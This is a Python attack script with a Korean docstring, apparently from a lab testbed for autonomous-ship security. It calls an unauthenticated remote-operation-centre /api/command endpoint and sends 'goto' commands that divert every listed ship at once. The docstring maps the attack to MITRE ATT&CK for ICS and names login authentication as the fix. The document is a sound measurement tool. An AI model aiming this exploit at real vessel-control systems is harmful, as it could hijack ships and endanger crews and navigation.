"""
⑦ 관제국 침해 (ROC API 무인증) — PART C · 지현진
------------------------------------------------
MITRE ATT&CK for ICS : T0883 (Internet Accessible Device) · 인증 부재(T0859 Valid Accounts 없음)
STRIDE               : Elevation of Privilege · Tampering

[취약 원리]
  ROC 의 HTTP /api/command 에 로그인·인증이 전혀 없다.
  → 콘솔에 닿을 수 있는 누구나 명령을 내릴 수 있다.
  한 ROC가 여러 척을 관제하므로, 한 번의 무인증 호출이 함대 전체로 번진다 (1:N).

[피해]
  로그인 없이 관제국을 통해 여러 척을 동시에 이탈시킨다.
  ③(브로커 직접)과 달리, 정식 '관제 창구'를 그대로 악용한다는 점이 다르다.

[대책 — 4차]
  관제 로그인/인증: 권한 있는 운용자만 /api/command 사용.

※ ①~⑥과 달리 여러 척을 동시에 노리므로, 배 2척(ship_a·ship_b)을 켠
  '전용 세션'에서 돌릴 것. (팀 측정 절차의 관제국 침해 회차와 동일)
  실행:  docker compose run --rm attacker python attacker/c_roc_api_abuse.py
"""
import argparse

import c_common as cc

# 두 순찰 구역 사이 바다 — 여기로 몰면 두 배가 모두 경로를 벗어난다.
DIVERT_LAT, DIVERT_LON = 37.2700, 126.3700


def run_once(lat=DIVERT_LAT, lon=DIVERT_LON, watch=25, ships=None):
    state = cc.get_state()
    targets = ships if ships else list(state.keys())
    print(f"[⑦ 관제국 침해] ROC /api/command 를 로그인 없이 호출 · 대상 {targets}", flush=True)
    if not targets:
        print("    대상 배가 없다. 배를 먼저 켜라 (ship_a·ship_b).", flush=True)
        return {"attack": "roc_api_abuse", "accepted_ships": [], "divert_count": 0}

    accepted = []
    for sid in targets:
        try:
            status, resp = cc.roc_post_command(
                {"ship_id": sid, "cmd": "goto", "lat": lat, "lon": lon})
            ok = bool(resp.get("ok"))
            print(f"    {sid}: HTTP {status} ok={ok}  (로그인·인증 없이 수용됨)", flush=True)
            if ok:
                accepted.append(sid)
        except Exception as e:
            print(f"    {sid}: 호출 실패 {e}", flush=True)

    after = cc.wait_states(targets, watch)
    diverted = [sid for sid in targets if after.get(sid, {}).get("mode") == "goto"]
    print(f"[결과] 로그인 없이 명령 수용된 배 {len(accepted)}척 · "
          f"실제 이탈(목적지 이동) {len(diverted)}척 → {diverted}", flush=True)
    print("       관제 로그인(4차) 적용 시 이 호출들은 거부되어 이탈 0척이 되어야 함.", flush=True)
    return {"attack": "roc_api_abuse",
            "accepted_ships": accepted, "divert_count": len(diverted), "diverted": diverted}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="⑦ 관제국 침해 (ROC API 무인증)")
    ap.add_argument("--lat", type=float, default=DIVERT_LAT)
    ap.add_argument("--lon", type=float, default=DIVERT_LON)
    ap.add_argument("--watch", type=int, default=25, help="관찰 시간(초)")
    ap.add_argument("--ships", nargs="*", default=None,
                    help="대상 배 지정 (비우면 ROC에 보이는 모든 배)")
    a = ap.parse_args()
    run_once(a.lat, a.lon, a.watch, a.ships)
